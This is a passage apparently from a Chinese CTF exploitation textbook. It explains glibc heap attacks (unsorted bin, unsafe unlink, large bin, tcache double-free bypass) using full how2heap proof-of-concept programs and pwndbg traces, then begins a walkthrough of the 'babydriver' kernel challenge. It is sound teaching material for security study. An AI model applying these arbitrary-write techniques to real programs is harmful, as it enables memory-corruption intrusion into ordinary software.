向下滚动，可以观察到以下内容。

```c
/* remove from unsorted list */
unsorted_chunks(av)->bk = bck;
bck->fd = unsorted_chunks (av);
```

当堆管理器取出 `victim` 时，它会将一个 `main_arena` 地址写入 `victim` 的 `bk` 指针所指向的内存。此时目标栈内存的状态是：

```
pwndbg> x/20gx 0x7fffffffe3d0
0x7fffffffe3d0: 0x000000000000000 0x0000000000000110
0x7fffffffe3e0: 0x00007ffff7dd1b78 0x00007fffffffe3d0
```

如果请求的内存大小与 `victim` 的大小完全匹配，即满足 `size == nb`，则返回该 chunk 并完成内存请求。这个过程就是 Unsorted Bin Attack，它通过将 main arena 的地址写入目标内存的 `0x10` 偏移处来修改 Unsorted Bin 的 `bk` 地址。（因为写操作是 `bck->fd = unsorted_chunks(av)`，即 `*(bk+0x10) = unsorted_chunks(av)`，所以是 `0x10` 的偏移量。）

如果不满足此条件，则执行以下操作。在后续操作中，堆管理器会根据 Unsorted Bin 中 chunk 的大小，将其存入 Small Bin 和 Large Bin。处理 Small Bin 的逻辑相对简单。

```c
victim_index = smallbin_index (size);
bck = bin_at (av, victim_index);
fwd = bck->fd;
...
mark_bin(av, victim_index);
victim->bk = bck;
victim->fd = fwd;
fwd->bk = victim;
bck->fd = victim;
```

获取对应大小的 Bin 链，然后将其插入到其头部。

Large Bin 的处理比较复杂，我们将在后面更详细地解释其逻辑。



此时，受害者的 chunk 已被放入 smallbins 中。
```
pwndbg> smallbins
smallbins
0x20: 0x602000 —▸ 0x7ffff7dd1b88 (main_arena+104) ◂← 0x602000
```

在第一次循环结束时，返回到循环的开头，此时获取 `victim` 作为目标栈地址，`bck` 作为 `victim` 的 `bk` 指针所指向的地址。注意 `bck` 必须是一个合法地址，因为当一个新的 `victim` 从 Unsorted Bin List 中移除时，`main_arena` 地址会被写入 `bck` 所指向的地址。如果 `bck` 指向非法内存，将导致非法写入地址，从而使程序终止并退出。

```c
/* remove from unsorted list */
unsorted_chunks (av)->bk = bck;
bck->fd = unsorted_chunks (av);
```

然后确定 chunk 的大小。
```c
if (size == nb)
```

这里 `victim` 的大小与我们请求的大小相同，因此直接设置 chunk 信息并返回 `victim` 所指向的内存，即目标栈地址。
```c
if (size == nb) {
    set_inuse_bit_at_offset (victim, size);
    if (av ! = &main_arena)
        set_non_main_arena (victim);
    check_malloced_chunk (av, victim, nb);
    void *p = chunk2mem (victim);
    alloc_perturb (p, bytes);
    return p;
}
```

#### 6.6.3.4 Unlink 攻击



##### Glibc Unlink 操作详解

当从 Bin List 中删除一个 Bin 时，会触发 unlink 操作。Glibc 中 unlink 操作的逻辑并不复杂，但有很多操作可以触发它。例如，当 Glibc 遇到相邻的空闲内存需要合并时，或者找到合适的 chunk 并将其从双向链表中移除时，等等。Glibc 中 Unlink 的源代码如下：

```c
/* Take a chunk off a bin list */
#define unlink(AV, P, BK, FD) { \
  FD = P->fd; \
  BK = P->bk; \
  if (__builtin_expect (FD->bk != P || BK->fd != P, 0)) \
    malloc_printerr (check_action, "corrupted double-linked list", P, AV); \
  else { \
    FD->bk = BK; \
    BK->fd = FD; \
    if (!in_smallbin_range (chunksize_nomask (P)) \
        && __builtin_expect (P->fd_nextsize != NULL, 0)) { \
      if (__builtin_expect (P->fd_nextsize->bk_nextsize != P, 0) \
          || __builtin_expect (P->bk_nextsize->fd_nextsize != P, 0)) \
        malloc_printerr (check_action, "corrupted double-linked list (not small)", P, AV); \
      if (FD->fd_nextsize == NULL) { \
        if (P->fd_nextsize == P) \
          FD->fd_nextsize = FD->bk_nextsize = FD; \
        else { \
          FD->fd_nextsize = P->fd_nextsize; \
          FD->bk_nextsize = P->bk_nextsize; \
          P->fd_nextsize->bk_nextsize = FD; \
          P->bk_nextsize->fd_nextsize = FD; \
        } \
      } else { \
        P->fd_nextsize->bk_nextsize = P->bk_nextsize; \
        P->bk_nextsize->fd_nextsize = P->fd_nextsize; \
      } \
    } \
  } \
}
```

Unlink 是处理双向链表时的一个基本操作，它有一个严格的检查来验证双向链表的完整性。然而，我们仍然可以通过使用指针混淆来绕过这个检查，最终实现任意地址写入以利用漏洞。以下代码是来自 `how2heap` 项目中关于 Unlink 的示例，它将解释如何使用 Unlink 实现任意内存写入。

```c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

uint64_t *chunk0_ptr;

int main() {
    fprintf(stderr, "Welcome to unsafe unlink 2.0!\n");
    fprintf(stderr, "Tested in Ubuntu 14.04/16.04 64bit.\n");
    fprintf(stderr, "This technique can be used when you have a pointer at a known location\n"
                    "to a region you can call unlink on.\n");
    fprintf(stderr, "The most common scenario is a vulnerable buffer that can be overflown\n"
                    "and has a global pointer.\n");

    int malloc_size = 0x80; //we want to be big enough not to use fastbins
    int header_size = 2;

    fprintf(stderr, "The point of this exercise is to use free to corrupt the global\n"
                    "chunk0_ptr to achieve arbitrary memory write.\n\n");

    chunk0_ptr = (uint64_t*) malloc(malloc_size); //chunk0
    uint64_t *chunk1_ptr = (uint64_t*) malloc(malloc_size); //chunk1

    fprintf(stderr, "The global chunk0_ptr is at %p, pointing to %p\n", &chunk0_ptr, chunk0_ptr);
    fprintf(stderr, "The victim chunk we are going to corrupt is at %p\n\n", chunk1_ptr);

    fprintf(stderr, "We create a fake chunk inside chunk0.\n");
    fprintf(stderr, "We setup the 'next_free_chunk' (fd) of our fake chunk to point near\n"
                    "to &chunk0_ptr so that P->fd->bk = P.\n");
    chunk0_ptr[2] = (uint64_t) & chunk0_ptr-(sizeof(uint64_t)*3);

    fprintf(stderr, "We setup the 'previous_free_chunk' (bk) of our fake chunk to point\n"
                    "near to &chunk0_ptr so that P->bk->fd = P.\n");
    fprintf(stderr, "With this setup we can pass this check: (P->fd->bk != P || P->bk->fd != P) == False\n");
    chunk0_ptr[3] = (uint64_t) & chunk0_ptr-(sizeof(uint64_t)*2);

    fprintf(stderr, "Fake chunk fd: %p\n",(void*) chunk0_ptr[2]);
    fprintf(stderr, "Fake chunk bk: %p\n\n",(void*) chunk0_ptr[3]);

    fprintf(stderr, "We assume that we have an overflow in chunk0 so that we can freely\n"
                    "change chunk1 metadata.\n");
    uint64_t *chunk1_hdr = chunk1_ptr - header_size;

    fprintf(stderr, "We shrink the size of chunk0 (saved as 'previous_size' in chunk1) so\n"
                    "that free will think that chunk0 starts where we placed our fake chunk.\n");
    fprintf(stderr, "It's important that our fake chunk begins exactly where the known\n"
                    "pointer points and that we shrink the chunk accordingly\n");
    chunk1_hdr[0] = malloc_size;

    fprintf(stderr, "If we had 'normally' freed chunk0, chunk1.previous_size would have been\n"
                    "0x90, however this is its new value: %p\n",(void*)chunk1_hdr[0]);

    fprintf(stderr, "We mark our fake chunk as free by setting 'previous_in_use' of chunk1\n"
                    "as False.\n\n");
    chunk1_hdr[1] &= ~1;

    fprintf(stderr, "Now we free chunk1 so that consolidate backward will unlink our fake\n"
                    "chunk, overwriting chunk0_ptr.\n");
    fprintf(stderr, "You can find the source of the unlink macro at\n"
                    "https://sourceware.org/git/?p=glibc.git;a=blob;f=malloc/malloc.c;h=ef04360b918bceca424482c6db03cc5ec90c3e00;hb=07c18a008c2ed8f5660adba2b778671db159a141#l1344\n\n");
    free(chunk1_ptr);

    fprintf(stderr, "At this point we can use chunk0_ptr to overwrite itself to point to\n"
                    "an arbitrary location.\n");
    char victim_string[8];
    strcpy(victim_string, "Hello!~");
    chunk0_ptr[3] = (uint64_t) victim_string;

    fprintf(stderr, "chunk0_ptr is now pointing where we want, we use it to overwrite our\n"
                    "victim string.\n");
    fprintf(stderr, "Original value: %s\n", victim_string);
    chunk0_ptr[0] = 0x41414142424242LL;
    fprintf(stderr, "New Value: %s\n", victim_string);
}
```

使用 GDB 调试此示例，并在第 46 行设置断点。

```
pwndbg> b 46
Note: breakpoint 2 also set at pc 0x4009b9.
Breakpoint 1 at 0x4009b9: file glibc_2.25/unsafe_unlink.c, line 46.
```

此时程序的堆布局如下。

```
0x603000: 0x0000000000000000 0x0000000000000091
0x603010: 0x0000000000000000 0x0000000000000000
0x603020: 0x0000000000602058 0x0000000000602060
0x603030: 0x0000000000000000 0x0000000000000000
0x603040: 0x0000000000000000 0x0000000000000000
0x603050: 0x0000000000000000 0x0000000000000000
0x603060: 0x0000000000000000 0x0000000000000000
0x603070: 0x0000000000000000 0x0000000000000000
0x603080: 0x0000000000000000 0x0000000000000000
0x603090: 0x0000000000000080 0x0000000000000090
0x6030a0: 0x0000000000000000 0x0000000000000000
0x6030b0: 0x0000000000000000 0x0000000000000000
0x6030c0: 0x0000000000000000 0x0000000000000000
0x6030d0: 0x0000000000000000 0x0000000000000000
0x6030e0: 0x0000000000000000 0x0000000000000000
0x6030f0: 0x0000000000000000 0x0000000000000000
0x603100: 0x0000000000000000 0x0000000000000000
0x603110: 0x0000000000000000 0x0000000000000000
0x603120: 0x0000000000000000 0x0000000000020ee1
```

`0x603090` 是一个待释放的 chunk，其头部信息显示前一个 chunk 处于已释放状态，大小为 `0x80`。

```c
4001 if (!prev_inuse(p)) {
4002   prevsize = p->prev_size;
4003   size += prevsize;
4004   p = chunk_at_offset(p, -((long) prevsize));
4005   unlink(av, p, bck, fwd);
4006 }
```

当 chunk `0x603090` 被释放时，`ptmalloc` 会检查该 chunk 的 `prev_inuse` 位是否为 0，然后将前一个 chunk 从链表中分离并合并为一个 chunk。`p` 指向 `0x603010` 处的 chunk，即 `&chunk0_ptr`，因此 `p` 的 `fd` 指向 `0x602058`（`&chunk0_ptr-(sizeof(uint64_t)*3)`）。

```
pwndbg> x/20gx 0x602058
0x602058: 0x0000000000000000 0x00007ffff7dd2540
0x602068: 0x0000000000000000 0x0000000000603010
```

`bk` 指向 `0x602060`（`&chunk0_ptr-(sizeof(uint64_t)*2)`）。

```
pwndbg> x/20gx 0x602060
0x602060: 0x00007ffff7dd2540 0x0000000000000000
0x602070 <chunk0_ptr>: 0x0000000000603010 0x0000000000000000
```

当内存按照此布局设置时，`unlink` 的第一个检查被绕过：

```
FD->bk != P || BK->fd != P
```

然后指向移除操作：

```
FD->bk = BK;
BK->fd = FD;
*(0x602058+0x18) = 0x602060
*(0x602060+0x10) = 0x602058
```

查看此时 `chunk0_ptr` 的信息，可以看到它的值被重写为 `0x602058`，这是存储 `chunk0_ptr` 的地址的 `0x18` 偏移处。

```
pwndbg> print &chunk0_ptr
$8 = (uint64_t **) 0x602070 <chunk0_ptr>
pwndbg> print chunk0_ptr
$9 = (uint64_t *) 0x602058
```

`chunk0_ptr[3] = (uint64_t) victim_string;`

`chunk0_ptr` 的指针被直接覆盖为 `victim_string` 的地址。此时，`chunk0_ptr` 指向以下信息。

```
pwndbg> print chunk0_ptr
$10 = (uint64_t *) 0x7fffffffe410
```

这样，我们就完成了 Unlink 攻击。

从 Unlink 的代码可以看出，当 Unlink 处理 Large Bin 时：

```c
__builtin_expect(P->fd_nextsize->bk_nextsize != P, 0)
__builtin_expect(P->bk_nextsize->fd_nextsize != P, 0)
```

这两个检查会失败，并触发：

```c
malloc_printerr (check_action, "corrupted double-linked list (not small)", P, AV);
```

然后继续执行以下操作。观察 `malloc_printerr` 的代码。

```c
static void
malloc_printerr (int action, const char *str, void *ptr, mstate ar_ptr)
{
  /* Avoid using this arena in future. We do not attempt to synchronize this with
     anything else because we minimally want to ensure that __libc_message gets its
     resources safely without stumbling on the current corruption. */
  if (ar_ptr)
    set_arena_corrupt (ar_ptr);
  if ((action & 5) == 5)
    __libc_message (action & 2, "%s\n", str);
  else if (action & 1) {
      char buf[2 * sizeof (uintptr_t) + 1];
      buf[sizeof (buf) - 1] = '\0';
      char *cp = _itoa_word ((uintptr_t) ptr, &buf[sizeof (buf) - 1], 16, 0);
      while (cp > buf)
        *--cp = '0';
      __libc_message (action & 2, "*** Error in `%s': %s: 0x%s ***\n",
                      __libc_argv[0] ? : "<unknown>", str, cp);
    }
  else if (action & 2)
    abort ();
}

void
__libc_message(enum __libc_message_action, const char *fmt, ...)
{
  ...
  if ((action & do_abort)) {
    if ((action & do_backtrace))
      BEFORE_ABORT(do_abort, written, fd);
    // Kill the application.
    abort();
  }
}
```



只要 `action & 2 != 1`，进程就不会被 abort 终止。而如果满足 `((action & 5) == 5)`，则 `malloc_printerr` 会打印错误信息以获取地址信息，程序将因 abort 而终止。

大 bin 的 unlink 操作可以用来获得向任意地址写入的机会，而不会因 `malloc_printerr` 终止程序。你们可以自行尝试源代码。

### 6.6.3.5 大 bin 攻击 (0CTF heapstormII)

在处理大 bin 时，堆管理器使用 `fd_nextsize` 和 `bk_nextsize` 按每个大 bin 的大小对链表进行排序。当 ptmalloc 处理链表时，我们可以绕过合法性检查，并将堆地址写入任意地址。同样，下面将描述如何利用 how2heap 项目中的 `large_bin_attack` 来实现这一点。

```c
#include<stdio.h>
#include<stdlib.h>

int main() {
    fprintf(stderr, "This file demonstrates large bin attack by writing a large unsigned long value into stack\n");
    fprintf(stderr, "In practice, large bin attack is generally prepared for further attacks, such as rewriting the global variable global_max_fast in libc for further fastbin attack\n\n");

    unsigned long stack_var1 = 0;
    unsigned long stack_var2 = 0;

    fprintf(stderr, "Let's first look at the targets we want to rewrite on stack:\n");
    fprintf(stderr, "stack_var1 (%p): %ld\n", &stack_var1, stack_var1);
    fprintf(stderr, "stack_var2 (%p): %ld\n\n", &stack_var2, stack_var2);

    unsigned long *p1 = malloc(0x320);
    fprintf(stderr, "Now, we allocate the first large chunk on the heap at: %p\n", p1 - 2);
    fprintf(stderr, "And allocate another fastbin chunk in order to avoid consolidating the next large chunk with the first large chunk during the free()\n\n");
    malloc(0x20);

    unsigned long *p2 = malloc(0x400);
    fprintf(stderr, "Then, we allocate the second large chunk on the heap at: %p\n", p2 - 2);
    fprintf(stderr, "And allocate another fastbin chunk in order to avoid consolidating the next large chunk with the second large chunk during the free()\n\n");
    malloc(0x20);

    unsigned long *p3 = malloc(0x400);
    fprintf(stderr, "Finally, we allocate the third large chunk on the heap at: %p\n", p3 - 2);
    fprintf(stderr, "And allocate another fastbin chunk in order to avoid consolidating the top chunk with the third large chunk during the free()\n\n");
    malloc(0x20);

    free(p1);
    free(p2);
    fprintf(stderr, "We free the first and second large chunks now and they will be inserted in the unsorted bin: [ %p <--> %p ]\n\n", (void *)(p2 - 2), (void *)(p2[0]));

    malloc(0x90);
    fprintf(stderr, "Now, we allocate a chunk with a size smaller than the freed first large chunk. This will move the freed second large chunk into the large bin freelist, use parts of the freed first large chunk for allocation, and reinsert the remaining of the freed first large chunk into the unsorted bin: [ %p ]\n\n", (void *)((char *)p1 + 0x90));

    free(p3);
    fprintf(stderr, "Now, we free the third large chunk and it will be inserted in the unsorted bin: [ %p <--> %p ] \n\n\n", (void *)(p3 - 2), (void *)(p3[0]));

    // ------------VULNERABILITY -----------
    fprintf(stderr, "Now emulating a vulnerability that can overwrite the freed second large chunk's \"size\" as well as its \"bk\" and \"bk_nextsize\" pointers\n");
    fprintf(stderr, "Basically, we decrease the size of the freed second large chunk to force malloc to insert the freed third large chunk at the head of the large bin freelist. To overwrite the stack variables, we set \"bk\" to 16 bytes before stack_var1 and \"bk_nextsize\" to 32 bytes before stack_var2\n\n");
    p2[-1] = 0x3f1;
    p2[0] = 0;
    p2[2] = 0;
    p2[1] = (unsigned long)(&stack_var1 - 2);
    p2[3] = (unsigned long)(&stack_var2 - 4);
    // ------------------------------------

    malloc(0x90);
    fprintf(stderr, "Let's malloc again, so the freed third large chunk being inserted into the large bin freelist. During this time, targets should have already been rewritten:\n");
    fprintf(stderr, "stack_var1 (%p): %p\n", &stack_var1, (void *)stack_var1);
    fprintf(stderr, "stack_var2 (%p): %p\n", &stack_var2, (void *)stack_var2);

    return 0;
}
```

使用 GDB 调试此程序，并在第 81 行设置断点。此时程序的堆布局如下。

```
unsortedbin
all: 0x6037a0 —▸ 0x6030a0 —▸ 0x7ffff7dd1b78 (main_arena+88) ◂— 0x6037a0
largebins
0x400: 0x603360 —▸ 0x7ffff7dd1f68 (main_arena+1096) ◂— 0x603360 /* '`3`' */
```

此时有两个 Unsorted Bin 和一个 Large Bin。Large Bin 是在第 74 行 `malloc(90)` 时，将一个大小为 Large Bin 的 Bin 从 Unsorted Bin 放入 Large Bin 链表而生成的。这个 Large Bin 的信息如下。

```
0x603360: 0x0000000000000000 0x0000000000000411
0x603370: 0x00007ffff7dd1f68 0x00007ffff7dd1f68
0x603380: 0x0000000000603360 0x0000000000603360
```

由于目前只有一个 Large Bin，`fd_nextsize` 和 `bk_nextsize` 都指向自身。

以下代码修改了 Large Bin 的结构信息。

```c
p2[-1] = 0x3f1;
p2[0] = 0;
p2[2] = 0;
p2[1] = (unsigned long)(&stack_var1 - 2);
p2[3] = (unsigned long)(&stack_var2 - 4);
```

让我们看看此时的结构信息：

```
0x603360: 0x0000000000000000 0x00000000000003f1
0x603370: 0x0000000000000000 0x00007fffffffe3e0
0x603380: 0x0000000000000000 0x00007fffffffe3d8
```

现在我们在 `_int_malloc` 函数处设置断点，然后进入该函数。由于请求的内存大小为 `0x90`，Unsorted Bin 中的两个 chunk 分别是 `0x410` 和 `0x290`。因此，Unsorted Bin 中的两个 chunk 将被放入各自大小的链表中。`0x290` 将被放入 Small Bin，`0x410` 将被放入 Large Bin。

以下是处理 Large Bin 的逻辑。

```c
if (in_smallbin_range (size))
{
    ...
}
else // 进入此分支。
{
    // 获取此大小的链表。
    victim_index = largebin_index (size);
    bck = bin_at (av, victim_index);
    fwd = bck->fd;

    // 按排序顺序维护大 bin
    // 链表不为空，因为之前已经释放了一个大小为 0x410 的大 bin。
    if (fwd != bck)
    {
        // 与 inuse 位进行或运算以加速比较
        ssize |= PREV_INUSE;

        // 如果小于最小的，则绕过下面的循环
        assert (chunk_main_arena (bck->bk));
        // 0x410 > 0x3f0，因此条件不满足。
        if ((unsigned long) (size) < (unsigned long) chunksize_nomask (bck->bk))
        {
            fwd = bck;
            bck = bck->bk;

            victim->fd_nextsize = fwd->fd;
            victim->bk_nextsize = fwd->fd->bk_nextsize;
            fwd->fd->bk_nextsize = victim;
            bk_nextsize->fd_nextsize = victim;
        }
        else
        {
            assert(chunk_main_arena (fwd));
            while ((unsigned long) size < chunksize_nomask (fwd))
            {
                fwd = fwd->fd_nextsize;
                assert(chunk_main_arena (fwd));
            }

            if ((unsigned long) size == (unsigned long) chunksize_nomask (fwd))
                fwd = fwd->fd; // 总是插入到第二个位置
            else // 进入此条件分支。
            {
                victim->fd_nextsize = fwd;
                victim->bk_nextsize = fwd->bk_nextsize;
                fwd->bk_nextsize = victim;
                victim->bk_nextsize->fd_nextsize = victim;
            }

            bck = fwd->bk; // bck 是另一个要写入的地址。
        }
    }
    else
        victim->fd_nextsize = victim->bk_nextsize = victim;
}
```

堆管理器根据构建的内存结构信息将新的 Large Bin 插入到双向链表中。

```c
victim->fd_nextsize = fwd;
victim->bk_nextsize = fwd->bk_nextsize;
fwd->bk_nextsize = victim;
victim->bk_nextsize->fd_nextsize = victim;
```

其中 `fwd` 是一个被修改过的 Large Bin，其结构信息如下。

```
0x603360: 0x0000000000000000 0x00000000000003f1
0x603370: 0x0000000000000000 0x00007fffffffe3e0
0x603380: 0x0000000000000000 0x00007fffffffe3d8
```

执行代码时：

```c
victim->bk_nextsize->fd_nextsize = victim;
```

之后，`victim` 的地址被写入 `0x00007fffffffe3d8+0x20`。

在接下来的操作中：

```c
victim->bk = bck;
victim->fd = fwd;
fwd->bk = victim;
bck->fd = victim;
```

`victim` 的地址也被写入 `bck` 的 `0x10` 偏移处。

总而言之，大 bin 攻击可用于将两个堆地址写入任意地址。你可以查看 0CTF 2018 的 heapstormII。该挑战的预期解法是使用大 bin 攻击在给定地址构造一个 chunk，并将其插入到 Unsorted Bin 中，从而在请求内存时能够直接获得目标内存。



#### 6.6.3.6 让生活更轻松：tcache

Ptmalloc2 在 Glibc 2.26 中引入了 `tcache` 机制，这极大地提升了堆管理器的性能，但也引入了更多的安全风险。`Tcache` 是一种单链表结构，使用 `tcache_put` 和 `tcache_get` 函数从链表中移除和插入条目。

```c
typedef struct tcache_entry {
    struct tcache_entry *next;
} tcache_entry;

static void tcache_put (mchunkptr chunk, size_t tc_idx) {
    tcache_entry *e = (tcache_entry *) chunk2mem (chunk);
    assert (tc_idx < TCACHE_MAX_BINS);
    e->next = tcache->entries[tc_idx];
    tcache->entries[tc_idx] = e;
    ++(tcache->counts[tc_idx]);
}

// Caller must ensure that we know tc_idx is valid and there's available chunks to remove
static void *tcache_get (size_t tc_idx) {
    tcache_entry *e = tcache->entries[tc_idx];
    assert (tc_idx < TCACHE_MAX_BINS);
    assert (tcache->entries[tc_idx] > 0);
    tcache->entries[tc_idx] = e->next;
    --(tcache->counts[tc_idx]);
    return (void *) e;
}
```

不同大小的块使用不同的链表，每个链表的缓存大小为 7。如果 `tcache` 链表的长度超过 7，则会按照 ptmalloc 之前版本的方式处理。因此，一旦 `tcache` 缓存被填满，你就可以利用之前版本的缺陷。

`tcache` 的结构类似于 `fastbin`，但没有 `fastbin` 的双重释放检查或对块大小的检查，这使得它更容易被利用。

#### 6.6.3.7 Glibc 2.29 中的 Tcache

在 Glibc 2.29 中，`tcache` 结构体中添加了 `key` 变量，`key` 在 `tcache_get` 中被清除，在 `tcache_put` 中被设置。

```c
typedef struct tcache_entry {
    struct tcache_entry *next;
    struct tcache_perthread_struct *key; // This field exists to detect double frees
} tcache_entry;

static __always_inline void tcache_put (mchunkptr chunk, size_t tc_idx) {
    tcache_entry *e = (tcache_entry *) chunk2mem (chunk);
    assert (tc_idx < TCACHE_MAX_BINS);
    // Mark this chunk as "in the tcache" so the test in _int_free will detect a double free
    e->key = tcache;
    e->next = tcache->entries[tc_idx];
    tcache->entries[tc_idx] = e;
    ++(tcache->counts[tc_idx]);
}

// Caller must ensure that we know tc_idx is valid and there's available chunks to remove
static __always_inline void *tcache_get (size_t tc_idx) {
    tcache_entry *e = tcache->entries[tc_idx];
    assert (tc_idx < TCACHE_MAX_BINS);
    assert (tcache->counts[tc_idx] > 0);
    tcache->entries[tc_idx] = e->next;
    --(tcache->counts[tc_idx]);
    e->key = NULL;
    return (void *) e;
}
```

这个 `key` 可以用来防止直接的双重释放，但它不是随机数，而是 `tcache` 的地址。

```c
size_t tc_idx = csize2tidx (size);
if (tcache ! = NULL && tc_idx < mp_.tcache_bins) {
    // Check to see if it's already in the tcache
    tcache_entry *e = (tcache_entry *) chunk2mem (p);
    /* This test succeeds on double free. However, we don't 100% trust it (it also matches
    random payload data at a 1 in 2^<size_t> chance), so verify it's not an unlikely
    coincidence before aborting. */
    if (__glibc_unlikely (e->key == tcache)) {
        tcache_entry *tmp;
        LIBC_PROBE (memory_tcache_double_free, 2, e, tc_idx);
        for (tmp = tcache->entries[tc_idx]; tmp; tmp = tmp->next)
            if (tmp == e)
                malloc_printerr ("free(): double free detected in tcache 2");
        /* If we get here, it was a coincidence. We've wasted a few cycles, but don't abort. */
    }
    if (tcache->counts[tc_idx] < mp_.tcache_count) {
        tcache_put(p, tc_idx);
        return;
    }
}
```

`key` 用于标记已释放的块以防止双重释放，但这种缓解措施可以通过先填满 `tcache` 然后使用 `fastbin` 来绕过检查。

## 6.7 Linux 内核 PWN

本节旨在帮助那些想学习 Linux 内核 PWN 但不知如何入门的读者进入 Linux 内核的世界。普通用户空间二进制 PWN 的最终目标是在目标机器上执行任意代码，而内核 PWN 的最终目标是利用漏洞在内核中执行任意特权代码。然而，它们之间存在一些共同点，例如流程都是逆向 → 寻找漏洞 → 利用漏洞。这三个流程构成了它们的门槛。例如，对于普通的二进制 PWN，只要你懂 C 语言和汇编，你就能逆向 C 代码。逆向 C++ 程序则需要具备使用 C++ 编程语言的能力，其他语言也是如此。漏洞利用需要创新思维，这是二进制安全最关键的方面。在最近的 CTF 比赛中，二进制 PWN 挑战中的漏洞类型只有少数几种，但在不同的挑战中，同一个漏洞可能有不同的利用方式，而且几乎每年都会出现几种新的利用类型（类似于数学考试）。内核空间 PWN 与用户空间 PWN 的区别在于逆向和可利用性，漏洞类型与普通二进制 PWN 并没有太大不同。虽然 Linux 内核是用 C 语言编写的，但逆向内核驱动程序也需要 Linux 内核和驱动程序的知识。

本节假设读者具备一些 Linux 内核和驱动程序的基础知识。由于内核 PWN 利用过于庞大和复杂，作者无法保证它们是详尽无遗的，因此它们不是本节的重点。

### 6.7.1 运行内核

以下是一个简单的例子，详细介绍了在 Linux 内核中解决 PWN 挑战的过程。该挑战是 2017 年 CISCN 的 “Babydriver”（挑战链接可在网上找到）。第 6.7.9 节还通过逆向工程提供了挑战的源代码，以便读者可以修改和编译。挑战中提供的文件包括：

*   `bzImage` – Linux 内核镜像文件。

*   `boot.sh` – Qemu 启动脚本。

*   `rootfs.cpio` – gzip 压缩的文件系统。

在安装了 Qemu 并支持 KVM 的操作系统上，执行 `boot.sh` 以启动挑战环境。

### 6.7.2 网络配置

如何传输文件？编写 Exploit 后，如何将其传输到服务器？如何从服务器获取文件？最简单的方法是通过网络传输，但在这种情况下，默认没有网络。因此，你需要在启动 Qemu 时添加以下网络参数。

```
-net user -device e1000
```

如果启动后仍然没有网络连接，那是因为内核没有为该类型的网卡编译驱动程序。你可以更改设备类型以启用网络。
查看 Qemu 支持模拟哪些网卡。

```
qemu-system-x86_64 -device help
```

此挑战的内核使用名为 `virtio-net-pci` 的网卡，需要使用命令 `ifconfig eth0 up` 启动，但由于系统不会自动使用 DHCP 获取 IP，你需要手动配置 IP。在用户模式下，只能通过外部 IP 进行文件传输，因此建议使用以下桥接模式。

```
-device virtio-net-pci,netdev=net -netdev bridge,br=virbr0,id=net
```

在 Ubuntu 环境中，可以使用命令 `apt install libvirt-bin bridge-utils virt-manager` 安装虚拟网卡，其中 `virbr0` 是环境中虚拟网卡的名称。

### 6.7.3 文件系统




除了互联网，还有哪些文件传输方法？也可以重新打包文件系统。在这种情况下，`cpio` 是文件系统，并使用 `gzip` 压缩格式进行压缩，可以使用以下命令解压。
```
mv rootfs.cpio roots.cpio.gz; gzip -d rootfs.cpio.gz
```
然后使用 `cpio` 命令将生成的文件解压到 `path` 目录。
```
mkdir path; cd path; cpio -idmv < ./rootfs.cpio
```
这样你就可以在 `path` 目录中获得该挑战的所有文件，你也可以将 Exploit 放入该目录并运行以下命令：
```
find . | cpio -o -H newc | gzip > ../rootfs.cpio
```
以进行重新打包和压缩。这允许你通过修改文件系统来与挑战环境传输文件。

### 6.7.4 初始化脚本

在文件系统中，根目录下的 `init` 文件通常是系统的启动脚本。示例。
```
#!/bin/sh
mount -t proc none /proc
mount -t sysfs none /sys
mount -t devtmpfs devtmpfs /dev
chown root:root flag
chmod 400 flag
exec 0</dev/console
exec 1>/dev/console
exec 2>/dev/console
insmod /lib/modules/4.4.72/babydriver.ko
chmod 777 /dev/babydev
echo -e "\nBoot took $(cut -d' ' -f1 /proc/uptime) seconds\n"
setsid cttyhack setuidgid 1000 sh
umount /proc
umount /sys
poweroff -d 0 -f
```
可以从中获得以下信息。

*   该挑战是让攻击者攻击 `babydriver.ko` 驱动程序，因此下一步是逆向分析该文件。

*   启动内核后，你将只拥有普通用户权限，因为脚本在 init 脚本中执行了命令 `setsid cttyhack setuidgid 1000 sh`，你可以通过注释掉该行来获得 root 权限。

请注意，在本地测试环境中拥有 root 权限是没用的。挑战的远程服务器通常提供普通用户权限，在本地成功测试 Exploit 后，你可以上传并运行 Exploit 以获得 root 权限，然后从远程服务器获取 flags。

### 6.7.5 内核调试

`GDB` 也可以用作 Linux 内核调试器，就像普通的 PWN 一样。在 Qemu 启动参数末尾添加 `-s` 参数会启动一个 `gdbserver`，监听本地端口 1234 以供内核调试器进行调试。或者，可以从 `bzImage` 中获取 `vmLinux`（内核二进制文件）用于 `GDB` 调试。
```
$ /usr/src/linux-headers-$(uname -r)/script/extract-vmlinux bzImage > vmlinux
```
调试符号通常从 CTF 内核 PWN 中移除，此挑战也不例外。对于这类驱动挑战，你可以通过逆向思维，使用带符号的版本进行调试。只要内核版本不是太低，通常可以下载相同版本的 Ubuntu 内核。从 [`​ddebs.​ubuntu.​com/​`](http://ddebs.ubuntu.com/) 获取带有调试符号的相应版本的 `vmLinux`，并替换挑战的 `bzImage`，你就可以使用带符号的内核更轻松地进行逆向和调试。

此外，在新版本的内核中，实际地址可能与内核 ELF 中的地址有偏差，这可能导致 `GDB` 无法识别符号，可以通过修改 Qemu 的启动参数添加 `nokaslr` 来避免。完整的启动参数是。
```
-append 'console=ttyS0 root=/dev/ram oops=panic panic=1 nokaslr'
```
这样，当内核启动时，实际地址与二进制文件中的地址匹配。
但对于无法获取符号的内核，我们如何设置断点？可以在内核启动后从 `/proc/kallsyms` 获取符号地址。
```
##### cat /proc/kallsyms |grep baby
ffffffffc0000000 t babyrelease	[babydriver]
ffffffffc00024d0 b babydev_struct	[babydriver]
ffffffffc0000030 t babyopen	[babydriver]
ffffffffc0000080 t babyioctl	[babydriver]
ffffffffc00000f0 t babywrite	[babydriver]
ffffffffc0000130 t babyread	[babydriver]
ffffffffc0002440 b babydev_no	[babydriver]
```

### 6.7.6 分析程序

经过之前的准备工作，让我们开始正题。许多人认为攻击内核很难，可能会觉得分析内核二进制文件很困难。通常，由于比赛可用时间有限，几乎不可能完全逆向整个内核，因此主要任务是寻找驱动类型的漏洞。正如在这个挑战中，一个自定义驱动程序通过 `insmod` 在 init 脚本中动态加载，因此很容易想到漏洞应该在那个驱动程序中。在现实世界的内核漏洞挖掘中，可以查看源代码，逆向的难度降低了。

在这种情况下，在文件系统中找到了 `babydriver.ko` 驱动程序，然后使用 `IDA` 进行逆向工程。代码量很小，漏洞很容易找到。
```c
int babyopen(struct inode *inode, struct file *filp) {
    babydev_struct.buf = kmem_cache_alloc_trace(kmalloc_caches[6], 37748928, 64);
    babydev_struct.len = 64;
    printk("device open\n");
    return 0;
}
```
